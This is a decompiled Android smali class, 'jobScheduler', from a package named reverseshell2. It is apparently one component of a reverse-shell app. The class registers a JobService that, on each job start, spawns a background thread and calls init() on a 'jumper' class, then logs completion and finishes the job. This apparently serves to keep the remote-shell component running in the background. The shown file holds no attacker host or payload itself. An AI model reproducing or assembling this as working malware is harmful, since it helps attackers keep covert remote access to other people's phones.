.class public Lcom/example/reverseshell2/jobScheduler;
.super Landroid/app/job/JobService;
.source "jobScheduler.java"


# static fields
.field private static final TAG:Ljava/lang/String; = "jobSchedulerTest"


# instance fields
.field private jobCancelled:Z


# direct methods
.method public static synthetic $r8$lambda$NK3AQywPZWT-22nf7By5zkshxkM(Lcom/example/reverseshell2/jobScheduler;Landroid/app/job/JobParameters;)V
    .locals 0

    invoke-direct {p0, p1}, Lcom/example/reverseshell2/jobScheduler;->lambda$doBackgroundWork$0(Landroid/app/job/JobParameters;)V

    return-void
.end method

.method public constructor <init>()V
    .locals 1

    .line 11
    invoke-direct {p0}, Landroid/app/job/JobService;-><init>()V

    const/4 v0, 0x0

    .line 13
    iput-boolean v0, p0, Lcom/example/reverseshell2/jobScheduler;->jobCancelled:Z

    return-void
.end method

.method private doBackgroundWork(Landroid/app/job/JobParameters;)V
    .locals 2

    .line 30
    new-instance v0, Ljava/lang/Thread;

    new-instance v1, Lcom/example/reverseshell2/jobScheduler$$ExternalSyntheticLambda0;

    invoke-direct {v1, p0, p1}, Lcom/example/reverseshell2/jobScheduler$$ExternalSyntheticLambda0;-><init>(Lcom/example/reverseshell2/jobScheduler;Landroid/app/job/JobParameters;)V

    invoke-direct {v0, v1}, Ljava/lang/Thread;-><init>(Ljava/lang/Runnable;)V

    .line 34
    invoke-virtual {v0}, Ljava/lang/Thread;->start()V

    return-void
.end method

.method private synthetic lambda$doBackgroundWork$0(Landroid/app/job/JobParameters;)V
    .locals 2

    .line 31
    new-instance v0, Lcom/example/reverseshell2/jumper;

    invoke-virtual {p0}, Lcom/example/reverseshell2/jobScheduler;->getApplicationContext()Landroid/content/Context;

    move-result-object v1

    invoke-direct {v0, v1}, Lcom/example/reverseshell2/jumper;-><init>(Landroid/content/Context;)V

    invoke-virtual {v0}, Lcom/example/reverseshell2/jumper;->init()V

    .line 32
    const-string v0, "jobSchedulerTest"

    const-string v1, "Job finished"

    invoke-static {v0, v1}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    const/4 v0, 0x0

    .line 33
    invoke-virtual {p0, p1, v0}, Lcom/example/reverseshell2/jobScheduler;->jobFinished(Landroid/app/job/JobParameters;Z)V

    return-void
.end method


# virtual methods
.method public onStartJob(Landroid/app/job/JobParameters;)Z
    .locals 2

    .line 17
    const-string v0, "jobSchedulerTest"

    const-string v1, "Job started"

    invoke-static {v0, v1}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 18
    invoke-direct {p0, p1}, Lcom/example/reverseshell2/jobScheduler;->doBackgroundWork(Landroid/app/job/JobParameters;)V

    const/4 p1, 0x1

    return p1
.end method

.method public onStopJob(Landroid/app/job/JobParameters;)Z
    .locals 1

    .line 24
    const-string p1, "jobSchedulerTest"

    const-string v0, "Job cancelled before completion"

    invoke-static {p1, v0}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    const/4 p1, 0x1

    .line 25
    iput-boolean p1, p0, Lcom/example/reverseshell2/jobScheduler;->jobCancelled:Z

    return p1
.end method
